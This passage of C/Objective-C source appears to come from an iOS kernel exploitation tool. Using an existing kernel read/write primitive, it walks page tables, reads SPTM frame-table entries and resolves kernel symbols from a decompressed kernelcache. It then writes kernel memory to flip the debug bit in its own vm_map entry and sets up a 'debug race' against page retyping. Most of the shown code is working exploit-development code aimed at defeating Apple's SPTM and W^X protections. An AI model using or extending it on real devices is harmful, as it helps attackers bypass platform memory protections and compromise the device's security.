    atomic_fetch_add_explicit(&gFL_ReuseChecks, 1, memory_order_relaxed);
    if (!haveSlot) {
        atomic_fetch_add_explicit(&gFL_ReuseMissSlot, 1,
                                  memory_order_relaxed);
        return;
    }
    if (!haveTwig) {
        atomic_fetch_add_explicit(&gFL_ReuseMissTwig, 1,
                                  memory_order_relaxed);
        return;
    }
    atomic_fetch_add_explicit(&gFL_ReuseValid, 1, memory_order_relaxed);
    bool l3Hit = (slotPa == twigLeafPa);
    bool dataHit = (slotPa == twigDataPa);
    if (l3Hit)
        atomic_fetch_add_explicit(&gFL_ReuseL3Hits, 1, memory_order_relaxed);
    if (dataHit)
        atomic_fetch_add_explicit(&gFL_ReuseDataHits, 1, memory_order_relaxed);
    if (l3Hit || dataHit) {
        unsigned long n = atomic_fetch_add_explicit(&gFL_ReuseHitLogs, 1,
                                                    memory_order_relaxed);
        if (n < 12) {
            fl_log("krw reuse hit worker=%d slot=%d slotPa=0x%llx "
                   "l3Pa=0x%llx dataPa=0x%llx l3hit=%d datahit=%d",
                   worker, slot, slotPa, twigLeafPa, twigDataPa,
                   l3Hit ? 1 : 0, dataHit ? 1 : 0);
        }
    }
}

// Sample the fixed RX/RW file-worker slots while they are stable (both maps
// faulted, after mprotect toggles, before teardown). On arm64 16K pages the
// expected permission bits are:
//   RX: AP[2] (bit 7) = 1 read-only, UXN (bit 54) = 0 executable
//   RW: UXN (bit 54) = 1 non-executable (PTE may be read-only for COW)
static void fl_krw_check_file_ptes(void)
{
    if (!gFLKRW.active || !gPageSize) return;
    for (int k = 0; k < 2; k++) {
        if (!atomic_load_explicit(&gFL_FileStable[k],
                                  memory_order_acquire)) continue;
        unsigned long gen =
            atomic_load_explicit(&gFL_FileGen[k], memory_order_acquire);
        uint64_t rxBase = (uint64_t)atomic_load_explicit(&gFL_FileRxVa[k],
                                                         memory_order_acquire);
        uint64_t rwBase = (uint64_t)atomic_load_explicit(&gFL_FileRwVa[k],
                                                         memory_order_acquire);
        if (!rxBase || !rwBase) continue;
        uint64_t rxVa = rxBase + 0x100;
        uint64_t rwVa = rwBase + 0x100;
        gFL_PteChecks++;
        uint64_t rxPte = 0, rwPte = 0, rxLeaf = 0, rwLeaf = 0;
        if (!fl_krw_pte_for_va(rxVa, &rxPte, &rxLeaf) ||
            !fl_krw_pte_for_va(rwVa, &rwPte, &rwLeaf)) {
            continue;
        }

        // Re-walk leaf tables and revalidate generation + stable + bases. A
        // worker that unmapped/recycled these VAs increments the generation
        // and clears stable before unmapping, so stale samples are discarded.
        uint64_t rxLeaf2 = 0, rwLeaf2 = 0, dummy = 0;
        if (!fl_krw_pte_for_va(rxVa, &dummy, &rxLeaf2) ||
            rxLeaf2 != rxLeaf ||
            !fl_krw_pte_for_va(rwVa, &dummy, &rwLeaf2) ||
            rwLeaf2 != rwLeaf ||
            !atomic_load_explicit(&gFL_FileStable[k],
                                  memory_order_acquire) ||
            atomic_load_explicit(&gFL_FileGen[k], memory_order_acquire) != gen ||
            (uint64_t)atomic_load_explicit(&gFL_FileRxVa[k],
                                           memory_order_acquire) != rxBase ||
            (uint64_t)atomic_load_explicit(&gFL_FileRwVa[k],
                                           memory_order_acquire) != rwBase) {
            continue;
        }
        gFL_PteValid++;
        uint8_t fteType = 0, fteFlags = 0;
        uint32_t fteLock = 0;
        bool haveType = false;
        if (gFLKRW.fte_ready) {
            uint64_t dataPa = rxPte & FL_KRW_TABLE_MASK;
            haveType = fl_krw_fte_read(dataPa, &fteType, &fteFlags, &fteLock);
            if (haveType) {
                if (gFLKRW.last_file_type >= 0 &&
                    (uint8_t)gFLKRW.last_file_type != fteType)
                    gFLKRW.file_type_changes++;
                gFLKRW.last_file_type = fteType;
            }
        }
        if (gFL_PteValid <= 6) {
            if (haveType)
                fl_log("krw pte sample worker=%d rxPte=0x%llx rwPte=0x%llx "
                       "fileType=0x%02x flags=0x%02x lock=0x%x",
                       k, rxPte, rwPte, fteType, fteFlags, fteLock);
            else
                fl_log("krw pte sample worker=%d rxPte=0x%llx rwPte=0x%llx",
                       k, rxPte, rwPte);
        }

        bool rxWritable = ((rxPte >> 7) & 1ULL) == 0;
        bool rxNonExec = ((rxPte >> 54) & 1ULL) != 0;
        bool rwExec = ((rwPte >> 54) & 1ULL) == 0;
        if (rxWritable || rxNonExec || rwExec) {
            uint64_t rx2 = 0, rw2 = 0;
            if (fl_krw_pte_for_va(rxVa, &rx2, NULL) && rx2 == rxPte &&
                fl_krw_pte_for_va(rwVa, &rw2, NULL) && rw2 == rwPte &&
                atomic_load_explicit(&gFL_FileStable[k],
                                     memory_order_acquire) &&
                atomic_load_explicit(&gFL_FileGen[k],
                                     memory_order_acquire) == gen) {
                atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                          memory_order_relaxed);
                fl_log("PTE W^X anomaly worker=%d rxPte=0x%llx rwPte=0x%llx",
                       k, rxPte, rwPte);
            }
        }
    }
}

static bool fl_krw_fte_read(uint64_t pa, uint8_t *type, uint8_t *flags,
                            uint32_t *lock)
{
    if (!gFLKRW.fte_ready || !gFLKRW.frame_table ||
        !gFLKRW.vm_first_phys) return false;
    if (pa < gFLKRW.vm_first_phys) return false;
    uint64_t off = pa - gFLKRW.vm_first_phys;
    if (off > (1ULL << 40)) return false;
    uint64_t idx = off >> 14;
    if (idx > (1ULL << 26)) return false;
    uint64_t entry = gFLKRW.frame_table + idx * 16ULL;
    uint64_t raw = 0;
    if (!fl_krw_rd64(entry, &raw)) return false;
    if (type) *type = (uint8_t)((raw >> 16) & 0xff);
    if (flags) *flags = (uint8_t)((raw >> 24) & 0xff);
    if (lock) *lock = (uint32_t)(raw & 0xffff);
    return true;
}

static bool fl_krw_write_all(int fd, const void *buf, size_t n)
{
    const uint8_t *p = (const uint8_t *)buf;
    size_t done = 0;
    while (done < n) {
        ssize_t w = write(fd, p + done, n - done);
        if (w <= 0) return false;
        done += (size_t)w;
    }
    return true;
}

#if SPTM_FRAMELOCK_HAVE_XPF
static bool fl_krw_init_fte(void)
{
    if (gFLKRW.fte_ready) return true;
    char machine[64] = {0}, build[64] = {0};
    size_t len = sizeof(machine);
    if (sysctlbyname("hw.machine", machine, &len, NULL, 0) != 0)
        machine[0] = 0;
    len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0)
        build[0] = 0;
    NSString *caches = NSSearchPathForDirectoriesInDomains(
        NSCachesDirectory, NSUserDomainMask, YES).firstObject;
    if (!caches.length) return false;
    NSString *kcdir = [caches stringByAppendingPathComponent:@"Kernelcaches"];
    NSString *kc = [kcdir stringByAppendingPathComponent:
        [NSString stringWithFormat:@"kernelcache.%s-%s.im4p",
         machine, build]];
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:kc]) {
        NSArray<NSString *> *files =
            [fm contentsOfDirectoryAtPath:kcdir error:nil];
        for (NSString *f in files) {
            if ([f hasPrefix:@"kernelcache"] && [f hasSuffix:@".im4p"]) {
                kc = [kcdir stringByAppendingPathComponent:f];
                break;
            }
        }
    }
    if (![fm fileExistsAtPath:kc]) {
        fl_log("krw FTE: kernelcache not found at %s", kc.UTF8String);
        return false;
    }
    NSString *sptm = [[NSBundle mainBundle]
        pathForResource:@"sptm.t8160.im4p" ofType:nil];
    if (!sptm.length) sptm = [[NSBundle mainBundle]
        pathForResource:@"sptm.t8160" ofType:@"im4p"];
    if (!sptm.length) {
        fl_log("krw FTE: bundled sptm.t8160.im4p missing");
        return false;
    }

    // Terminus caches the kernelcache in Apple's IM4P/LZFSE wrapper. XPF's
    // kernel path expects a Mach-O (or its own kcomp IMG4). Detect and
    // decompress the LZFSE "bvx..." stream, and fix the arm64e.x1 cpusubtype
    // (0xC000000C on this 27.2.1 kernelcache) that XPF's slice matcher lacks.
    char tempKCPath[PATH_MAX] = {0};
    int kfd = open(kc.fileSystemRepresentation, O_RDONLY);
    struct stat kst;
    void *kraw = MAP_FAILED;
    if (kfd >= 0 && fstat(kfd, &kst) == 0 && kst.st_size > 32) {
        kraw = mmap(NULL, (size_t)kst.st_size, PROT_READ, MAP_PRIVATE, kfd, 0);
    }
    if (kfd >= 0) close(kfd);
    if (kraw != MAP_FAILED) {
        size_t ksize = (size_t)kst.st_size;
        uint32_t kmagic = 0;
        memcpy(&kmagic, kraw, sizeof(kmagic));
        bool alreadyMacho = (kmagic == MH_MAGIC_64 ||
                             kmagic == FAT_CIGAM || kmagic == FAT_MAGIC);
        const uint8_t *plain = NULL;
        size_t plainSize = 0;
        uint8_t *dst = NULL;
        size_t cap = 0;
        bool compressed = false;
        if (alreadyMacho) {
            plain = (const uint8_t *)kraw;
            plainSize = ksize;
        } else {
            size_t off = 0;
            for (size_t i = 0; i + 4 < ksize && i < 4096; i++) {
                if (memcmp((const uint8_t *)kraw + i, "bvx", 3) == 0) {
                    off = i;
                    break;
                }
            }
            if (off) {
                cap = 512u << 20;
                dst = mmap(NULL, cap, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE | MAP_ANON, -1, 0);
                if (dst != MAP_FAILED) {
                    size_t n = compression_decode_buffer(dst, cap,
                        (const uint8_t *)kraw + off, ksize - off,
                        NULL, COMPRESSION_LZFSE);
                    if (n) {
                        plain = dst;
                        plainSize = n;
                        compressed = true;
                    }
                }
            }
        }

        bool needTemp = compressed;
        bool patchSubtype = false;
        if (plain && plainSize >= 16) {
            uint32_t pmagic = 0;
            memcpy(&pmagic, plain, sizeof(pmagic));
            if (pmagic == MH_MAGIC_64) {
                int32_t cputype = 0, subtype = 0;
                memcpy(&cputype, plain + 4, sizeof(cputype));
                memcpy(&subtype, plain + 8, sizeof(subtype));
                if (cputype == CPU_TYPE_ARM64 &&
                    subtype != CPU_SUBTYPE_ARM64E &&
                    subtype != (int32_t)0xC0000002) {
                    needTemp = true;
                    patchSubtype = true;
                }
            }
        }

        if (needTemp && plain && plainSize > 0) {
            NSString *tmpl = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"sptm-kc-XXXXXX"];
            char *mkt = strdup(tmpl.fileSystemRepresentation);
            int ofd = mkt ? mkstemp(mkt) : -1;
            bool ok = false;
            if (ofd >= 0) {
                if (patchSubtype && plainSize >= 16) {
                    int32_t subtype = CPU_SUBTYPE_ARM64E;
                    ok = fl_krw_write_all(ofd, plain, 8) &&
                         fl_krw_write_all(ofd, &subtype, sizeof(subtype)) &&
                         fl_krw_write_all(ofd, plain + 12, plainSize - 12);
                } else {
                    ok = fl_krw_write_all(ofd, plain, plainSize);
                }
                close(ofd);
                if (ok) {
                    strlcpy(tempKCPath, mkt, sizeof(tempKCPath));
                    kc = [NSString stringWithUTF8String:tempKCPath];
                    fl_log("krw FTE: prepared kernelcache %zu bytes%s%s",
                           plainSize,
                           compressed ? " (LZFSE decompressed)" : "",
                           patchSubtype ? " (cpusubtype patched)" : "");
                } else {
                    unlink(mkt);
                }
            }
            free(mkt);
        }

        if (dst && dst != MAP_FAILED) munmap(dst, cap);
        munmap(kraw, ksize);
    }

    int rc = xpf_start_with_kernel_path(kc.fileSystemRepresentation,
                                        sptm.fileSystemRepresentation, NULL);
    if (rc != 0) {
        const char *err = xpf_get_error();
        fl_log("krw FTE: xpf start failed rc=%d err=%s kc=%s sptm=%s",
               rc, err ?: "?", kc.UTF8String, sptm.UTF8String);
        if (tempKCPath[0]) unlink(tempKCPath);
        return false;
    }
    uint64_t ftSym = xpf_item_resolve("kernelSymbol.libsptm_frame_table");
    uint64_t vfSym = xpf_item_resolve("kernelSymbol.vm_first_phys");
    if (!ftSym) ftSym = xpf_item_resolve("libsptm_frame_table");
    if (!vfSym) vfSym = xpf_item_resolve("vm_first_phys");
    const char *xerr = xpf_get_error();
    if (!ftSym || !vfSym) {
        fl_log("krw FTE: xpf symbols missing ft=0x%llx vf=0x%llx err=%s",
               ftSym, vfSym, xerr ?: "none");
        xpf_stop();
        if (tempKCPath[0]) unlink(tempKCPath);
        return false;
    }
    xpf_stop();
    if (tempKCPath[0]) unlink(tempKCPath);
    uint64_t slide = gFLKRW.slide;
    uint64_t rawFt = 0, vf = 0;
    if (!fl_krw_rd64(ftSym + slide, &rawFt) ||
        !fl_krw_rd64(vfSym + slide, &vf)) {
        fl_log("krw FTE: symbol read failed ftSym=0x%llx vfSym=0x%llx "
               "slide=0x%llx", ftSym, vfSym, slide);
        return false;
    }
    // The frame table pointer can be a PAPT aperture alias (0xfffffd...)
    // which must be kept raw; xpaci/sign-extension would destroy it.
    uint64_t ft = fl_is_aperture_addr(rawFt) ? rawFt : fl_norm_ptr(rawFt);
    if (!ft || !vf) {
        fl_log("krw FTE: invalid values rawFt=0x%llx ft=0x%llx vf=0x%llx",
               rawFt, ft, vf);
        return false;
    }
    gFLKRW.frame_table = ft;
    gFLKRW.vm_first_phys = vf;
    gFLKRW.fte_ready = 1;
    gFLKRW.last_file_type = -1;
    fl_log("krw FTE telemetry active: frame_table=0x%llx(raw=0x%llx) "
           "vm_first_phys=0x%llx", ft, rawFt, vf);
    return true;
}
#else
static bool fl_krw_init_fte(void)
{
    fl_log("krw FTE: disabled in this build (no XPF)");
    return false;
}
#endif

static const char *fl_fte_type_name(uint8_t t)
{
    switch (t) {
    case 0x00: return "SPTM_UNTYPED";
    case 0x02: return "SPTM_DEFAULT";
    case 0x0b: return "XNU_DEFAULT";
    case 0x0c: return "XNU_RO";
    case 0x0d: return "XNU_RO_DBG_RW";
    case 0x0e: return "XNU_USER_EXEC";
    case 0x0f: return "XNU_USER_DEBUG";
    case 0x10: return "XNU_USER_JIT";
    case 0x11: return "XNU_USER_TPRO";
    case 0x12: return "XNU_USER_ROOT_TABLE";
    case 0x13: return "XNU_SHARED_ROOT_TABLE";
    case 0x14: return "XNU_PAGE_TABLE";
    case 0x15: return "XNU_PAGE_TABLE_SHARED";
    case 0x16: return "XNU_PAGE_TABLE_ROZONE";
    case 0x17: return "XNU_PAGE_TABLE_COMMPAGE";
    case 0x18: return "XNU_IOMMU";
    case 0x19: return "XNU_ROZONE";
    case 0x1a: return "XNU_IO";
    case 0x1b: return "XNU_PROTECTED_IO";
    case 0x1c: return "XNU_COPROCESSOR_RO_IO";
    case 0x1d: return "XNU_COMMPAGE_RW";
    case 0x1e: return "XNU_COMMPAGE_RO";
    case 0x1f: return "XNU_COMMPAGE_RX";
    case 0x20: return "XNU_TAG_STORAGE";
    case 0x21: return "XNU_STAGE2_ROOT_TABLE";
    case 0x22: return "XNU_STAGE2_PAGE_TABLE";
    case 0x23: return "XNU_KERNEL_RESTRICTED";
    case 0x24: return "XNU_CPUTRACE_PA_BUFFER";
    case 0x25: return "XNU_CPUTRACE_VA_BUFFER";
    default: return "?";
    }
}

static void fl_fte_log_va(const char *tag, uint64_t va)
{
    if (!gFLKRW.fte_ready) return;
    uint64_t dataPa = 0, leafPa = 0;
    uint8_t type = 0, flags = 0;
    uint32_t lock = 0;
    if (!fl_krw_probe_page_pa(va, &dataPa, &leafPa)) {
        fl_log("krw fte probe %s va=0x%llx pte walk failed", tag, va);
        return;
    }
    if (!fl_krw_fte_read(dataPa, &type, &flags, &lock)) {
        fl_log("krw fte probe %s va=0x%llx pa=0x%llx fte read failed",
               tag, va, dataPa);
        return;
    }
    fl_log("krw fte probe %s va=0x%llx pa=0x%llx type=0x%02x(%s) "
           "flags=0x%02x lock=0x%x",
           tag, va, dataPa, type, fl_fte_type_name(type), flags, lock);
}

static void fl_krw_probe_retype_paths(void)
{
    if (!gFLKRW.active || !gPageSize) return;
    const size_t pg = gPageSize;

    // 1. MAP_JIT RWX path
    errno = 0;
    uint8_t *jit = mmap(NULL, pg, PROT_READ | PROT_WRITE | PROT_EXEC,
                        MAP_JIT | MAP_PRIVATE | MAP_ANON, -1, 0);
    if (jit != MAP_FAILED) {
        jit[0] = 0x41;
        fl_barrier();
        fl_fte_log_va("jit-initial", (uint64_t)jit);
        (void)mprotect(jit, pg, PROT_NONE);
        (void)mprotect(jit, pg, PROT_READ | PROT_WRITE);
        jit[0] = 0x42;
        fl_barrier();
        fl_fte_log_va("jit-after-rw-write", (uint64_t)jit);
        (void)mprotect(jit, pg, PROT_NONE);
        (void)mprotect(jit, pg, PROT_READ | PROT_WRITE | PROT_EXEC);
        jit[0] = 0x43;
        fl_barrier();
        fl_fte_log_va("jit-after-rwx-write", (uint64_t)jit);
        munmap(jit, pg);
    } else {
        fl_log("retype probe: MAP_JIT failed errno=%d (%s)",
               errno, strerror(errno));
    }

    // 2. MAP_TPRO path (private anonymous, then shared anonymous)
    errno = 0;
    uint8_t *tp = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                       MAP_TPRO | MAP_PRIVATE | MAP_ANON, -1, 0);
    if (tp != MAP_FAILED) {
        tp[0] = 0x51;
        fl_barrier();
        fl_fte_log_va("tpro-private", (uint64_t)tp);
        munmap(tp, pg);
    } else {
        fl_log("retype probe: MAP_TPRO private-ANON failed errno=%d (%s)",
               errno, strerror(errno));
    }
    errno = 0;
    uint8_t *ts = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                       MAP_TPRO | MAP_SHARED | MAP_ANON, -1, 0);
    if (ts != MAP_FAILED) {
        ts[0] = 0x52;
        fl_barrier();
        fl_fte_log_va("tpro-shared", (uint64_t)ts);
        munmap(ts, pg);
    } else {
        fl_log("retype probe: MAP_TPRO SHARED-ANON failed errno=%d (%s)",
               errno, strerror(errno));
    }

    // 3. Copied signed __TEXT page: RX private + shared writable write fault
    NSString *exe = [NSBundle mainBundle].executablePath;
    if (exe.length && gFL_SignedFileOff >= 0) {
        NSString *tmp = [NSTemporaryDirectory()
            stringByAppendingPathComponent:@"sptm-retype-copy"];
        NSFileManager *fm = [NSFileManager defaultManager];
        [fm removeItemAtPath:tmp error:nil];
        NSError *copyErr = nil;
        if ([fm copyItemAtPath:exe toPath:tmp error:&copyErr]) {
            int cfd = open(tmp.fileSystemRepresentation, O_RDWR);
            if (cfd >= 0) {
                uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                   MAP_PRIVATE, cfd, gFL_SignedFileOff);
                if (rx != MAP_FAILED) {
                    volatile uint8_t v = rx[0];
                    (void)v;
                    fl_fte_log_va("copy-rx", (uint64_t)rx);
                } else {
                    fl_log("retype probe: copy RX failed errno=%d (%s)",
                           errno, strerror(errno));
                }
                uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                   MAP_SHARED, cfd, gFL_SignedFileOff);
                if (rw != MAP_FAILED) {
                    volatile uint8_t old = rw[0x100];
                    rw[0x100] = old; // write fault, same byte
                    fl_barrier();
                    fl_fte_log_va("copy-rw-write", (uint64_t)rw);
                } else {
                    fl_log("retype probe: copy shared-RW failed errno=%d (%s)",
                           errno, strerror(errno));
                }
                if (rx != MAP_FAILED) fl_fte_log_va("copy-rx-after", (uint64_t)rx);
                if (rw != MAP_FAILED) munmap(rw, pg);
                if (rx != MAP_FAILED) munmap(rx, pg);
                close(cfd);
            } else {
                fl_log("retype probe: copy O_RDWR failed errno=%d (%s)",
                       errno, strerror(errno));
            }
            [fm removeItemAtPath:tmp error:nil];
        } else {
            fl_log("retype probe: copy exe failed errno=%d (%s)",
                   errno, copyErr ? copyErr.localizedDescription.UTF8String : "?");
        }
    }

    // 4. Anonymous RX mapping + mach_vm_protect(VM_PROT_COPY)
    errno = 0;
    uint8_t *arx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                        MAP_PRIVATE | MAP_ANON, -1, 0);
    if (arx != MAP_FAILED) {
        volatile uint8_t v = arx[0];
        (void)v;
        fl_barrier();
        fl_fte_log_va("anon-rx", (uint64_t)arx);
        kern_return_t kr = mach_vm_protect(mach_task_self(),
            (mach_vm_address_t)((uintptr_t)arx & ~(uintptr_t)(pg - 1)),
            (mach_vm_size_t)pg, FALSE,
            VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY);
        fl_log("retype probe: mach_vm_protect(anon RX, COPY|RW) kr=%d", kr);
        if (kr == KERN_SUCCESS) {
            arx[0] = 0x61; // write fault, should mark/copy debug mapping
            fl_barrier();
            fl_fte_log_va("anon-rx-copy-rw", (uint64_t)arx);
        }
        munmap(arx, pg);
    } else {
        fl_log("retype probe: anon RX mmap failed errno=%d (%s)",
               errno, strerror(errno));
    }

    // 5. File-backed MAP_TPRO (anonymous MAP_TPRO was EINVAL above)
    if (exe.length) {
        int afd = open(exe.fileSystemRepresentation, O_RDONLY);
        if (afd >= 0) {
            errno = 0;
            uint8_t *fp = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                               MAP_TPRO | MAP_PRIVATE, afd, 0);
            if (fp != MAP_FAILED) {
                volatile uint8_t v = fp[0];
                (void)v;
                fl_fte_log_va("tpro-file-private-read", (uint64_t)fp);
                fp[0] = v; // write fault (COW for private)
                fl_barrier();
                fl_fte_log_va("tpro-file-private-write", (uint64_t)fp);
                munmap(fp, pg);
            } else {
                fl_log("retype probe: MAP_TPRO file private failed errno=%d (%s)",
                       errno, strerror(errno));
            }
            close(afd);
        }
    }

    // 6. mach_vm_protect(VM_PROT_COPY) on a signed executable page mapping
    if (exe.length && gFL_SignedFileOff >= 0) {
        int sfd = open(exe.fileSystemRepresentation, O_RDONLY);
        if (sfd >= 0) {
            uint8_t *srx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                                MAP_PRIVATE, sfd, gFL_SignedFileOff);
            if (srx != MAP_FAILED) {
                volatile uint8_t v = srx[0];
                (void)v;
                fl_barrier();
                fl_fte_log_va("signed-rx-before-copy", (uint64_t)srx);
                kern_return_t kr = mach_vm_protect(mach_task_self(),
                    (mach_vm_address_t)((uintptr_t)srx & ~(uintptr_t)(pg - 1)),
                    (mach_vm_size_t)pg, FALSE,
                    VM_PROT_READ | VM_PROT_WRITE | VM_PROT_COPY);
                fl_log("retype probe: mach_vm_protect(signed RX, COPY|RW) kr=%d", kr);
                if (kr == KERN_SUCCESS) {
                    srx[0] = v;
                    fl_barrier();
                    fl_fte_log_va("signed-rx-after-copy-rw", (uint64_t)srx);
                }
                munmap(srx, pg);
            } else {
                fl_log("retype probe: signed RX mmap failed errno=%d", errno);
            }
            close(sfd);
        }
    }
}

static bool fl_krw_plausible_kptr(uint64_t v)
{
    if (!v) return false;
    if (fl_is_aperture_addr(v)) return true;
    uint64_t normalized = v | 0x0F00000000000000ULL;
    uint64_t canon = fl_sign_extend_ptr(normalized,
        gFLKRW.va_bits ? gFLKRW.va_bits : 42);
    uint64_t top = canon >> 40;
    return top == 0xfffffeULL || top == 0xffffffULL ||
           top == 0xfffffdULL;
}

// Toggle vme_xnu_user_debug (bit 23 on iOS 27) in our own vm_map entry.
static bool fl_krw_toggle_debug_flag(uint64_t va, bool set,
                                     uint64_t *entryOut,
                                     uint64_t *flagsOut,
                                     uint64_t *oldFlagsOut)
{
    if (!gFLKRW.pmap_ready || !gFLKRW.map) return false;
    uint64_t firstRaw = 0;
    if (!fl_krw_rd64(gFLKRW.map + 0x0, &firstRaw)) return false;
    uint64_t cur = fl_norm_ptr(firstRaw);
    if (!fl_krw_plausible_kptr(cur)) return false;
    for (unsigned i = 0; i < 200000; i++) {
        uint64_t start = 0, end = 0, flags = 0, nextRaw = 0;
        if (!fl_krw_rd64(cur + 0x10, &start) ||
            !fl_krw_rd64(cur + 0x18, &end)) return false;
        if (start <= va && va < end && end > start) {
            if (!fl_krw_rd64(cur + 0x38, &flags)) return false;
            uint64_t oldFlags = flags;
            if (set)
                flags |= (1ULL << 23);
            else
                flags &= ~(1ULL << 23);
            if (krw_kwritebuf(cur + 0x38, &flags, sizeof(flags)) !=
                KRWStatusOK) {
                return false;
            }
            if (entryOut) *entryOut = cur;
            if (flagsOut) *flagsOut = flags;
            if (oldFlagsOut) *oldFlagsOut = oldFlags;
            return true;
        }
        if (!fl_krw_rd64(cur + 0x8, &nextRaw)) return false;
        uint64_t next = fl_norm_ptr(nextRaw);
        if (!next || next == cur || !fl_krw_plausible_kptr(next)) break;
        cur = next;
    }
    return false;
}

static void fl_krw_probe_debug_retype(void)
{
    if (!gFLKRW.active || !gFLKRW.fte_ready || !gFLKRW.map ||
        !gFLKRW.pmap_ready || !gPageSize) return;
    const size_t pg = gPageSize;
    NSString *path = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"sptm-debug-page"];
    int fd = open(path.fileSystemRepresentation,
                  O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) {
        fl_log("retype probe: debug temp file open failed errno=%d", errno);
        return;
    }
    uint8_t *buf = calloc(1, pg);
    if (!buf) { close(fd); unlink(path.fileSystemRepresentation); return; }
    for (size_t i = 0; i < pg; i += 4096) buf[i] = (uint8_t)(0xA0 + (i >> 12));
    (void)write(fd, buf, pg);

    uint8_t *a = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_PRIVATE, fd, 0);
    if (a == MAP_FAILED) {
        fl_log("retype probe: debug mmap A failed errno=%d", errno);
        free(buf); close(fd); unlink(path.fileSystemRepresentation); return;
    }
    uint64_t entry = 0, newFlags = 0, oldFlags = 0;
    bool toggled = fl_krw_toggle_debug_flag((uint64_t)a, true,
                                            &entry, &newFlags, &oldFlags);
    fl_log("retype probe: vm_map_entry debug toggle=%d va=%p entry=0x%llx "
           "flags 0x%llx -> 0x%llx", toggled ? 1 : 0, a, entry,
           oldFlags, newFlags);
    if (toggled) {
        volatile uint8_t v = a[0];
        (void)v;
        fl_barrier();
        fl_fte_log_va("debug-fault-a", (uint64_t)a);

        ssize_t wr = pwrite(fd, buf, pg, 0);
        int werr = errno;
        fl_log("retype probe: debug pwrite same bytes=%zd errno=%d", wr, werr);

        uint8_t *b = mmap(NULL, pg, PROT_READ, MAP_PRIVATE, fd, 0);
        if (b != MAP_FAILED) {
            volatile uint8_t bv = b[0];
            (void)bv;
            fl_barrier();
            fl_fte_log_va("debug-after-pwrite-b", (uint64_t)b);
            munmap(b, pg);
        }
        volatile uint8_t v2 = a[0];
        (void)v2;
        fl_barrier();
        fl_fte_log_va("debug-refault-a", (uint64_t)a);
    }
    munmap(a, pg);
    free(buf);
    close(fd);
    unlink(path.fileSystemRepresentation);
}

static bool fl_krw_setup_debug_race(void)
{
    if (!gFLKRW.active || !gFLKRW.map ||
        !gFLKRW.pmap_ready || !gPageSize) return false;
    const size_t pg = gPageSize;
    const size_t npages = 8;
    const size_t size = npages * pg;
    NSString *path = [NSTemporaryDirectory()
        stringByAppendingPathComponent:@"sptm-debug-race"];
    int fd = open(path.fileSystemRepresentation,
                  O_RDWR | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) {
        fl_log("debug race: open failed errno=%d", errno);
        return false;
    }
    uint8_t *buf = calloc(1, size);
    if (!buf) { close(fd); unlink(path.fileSystemRepresentation); return false; }
    for (size_t i = 0; i < size; i++) buf[i] = (uint8_t)(0x33 + (i & 0x3F));
    if (write(fd, buf, size) != (ssize_t)size) {
        fl_log("debug race: initial write failed errno=%d", errno);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    uint8_t *map = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) {
        fl_log("debug race: mmap failed errno=%d", errno);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    uint64_t entry = 0, newFlags = 0, oldFlags = 0;
    bool toggled = fl_krw_toggle_debug_flag((uint64_t)map, true,
                                            &entry, &newFlags, &oldFlags);
    fl_log("debug race: map=%p size=%zu entry=0x%llx debugFlag=%d flags "
           "0x%llx->0x%llx", map, size, entry, toggled ? 1 : 0,
           oldFlags, newFlags);
    if (!toggled) {
        munmap(map, size);
        free(buf); close(fd); unlink(path.fileSystemRepresentation);
        return false;
    }
    gFL_DebugMap = map;
    gFL_DebugBuf = buf;
    gFL_DebugSize = size;
    gFL_DebugFd = fd;
    strlcpy(gFL_DebugPath, path.fileSystemRepresentation,
            sizeof(gFL_DebugPath));
    // Fault one page and verify the frame is XNU_USER_DEBUG.
    volatile uint8_t v = map[0];
    (void)v;
    fl_barrier();
    fl_fte_log_va("debug-race-initial", (uint64_t)map);
    atomic_store_explicit(&gFL_DebugReady, 1, memory_order_release);
    return true;
}

static void fl_krw_cleanup_debug_race(void)
{
    atomic_store_explicit(&gFL_DebugReady, 0, memory_order_release);
    if (gFL_DebugMap) {
        munmap(gFL_DebugMap, gFL_DebugSize);
        gFL_DebugMap = NULL;
    }
    if (gFL_DebugBuf) {
        free(gFL_DebugBuf);
        gFL_DebugBuf = NULL;
    }
    if (gFL_DebugFd >= 0) {
        close(gFL_DebugFd);
        gFL_DebugFd = -1;
    }
    if (gFL_DebugPath[0]) {
        unlink(gFL_DebugPath);
        gFL_DebugPath[0] = 0;
    }
    gFL_DebugSize = 0;
}

static void fl_krw_start(void)
{
    memset(&gFLKRW, 0, sizeof(gFLKRW));
    if (!krw_is_ready() || getpagesize() != 0x4000) {
        fl_log("krw telemetry unavailable (not ready or non-16K pages)");
        return;
    }
    if (!fl_krw_load_papt()) {
        fl_log("krw telemetry unavailable: PAPT aperture table load failed");
        return;
    }
    if (!fl_krw_init_pmap()) {
        fl_log("krw telemetry unavailable: self pmap walk failed");
        return;
    }
    gFLKRW.active = 1;
    fl_log("krw telemetry active: va_bits=%u slide=0x%llx "
           "pmap=0x%llx root=0x%llx/0x%llx papt_ranges=%u",
           gFLKRW.va_bits, gFLKRW.slide, gFLKRW.pmap,
           gFLKRW.root_va, gFLKRW.root_pa, gFLKRW.npapt);
    (void)fl_krw_init_fte();
}

static void fl_krw_sample_twigs(void)
{
    if (!gFLKRW.active || !gPTBase || !gTwigSpan) return;
    uint64_t cur[FL_KRW_TWIG_MAX] = {0};
    uint8_t types[FL_KRW_TWIG_MAX] = {0};
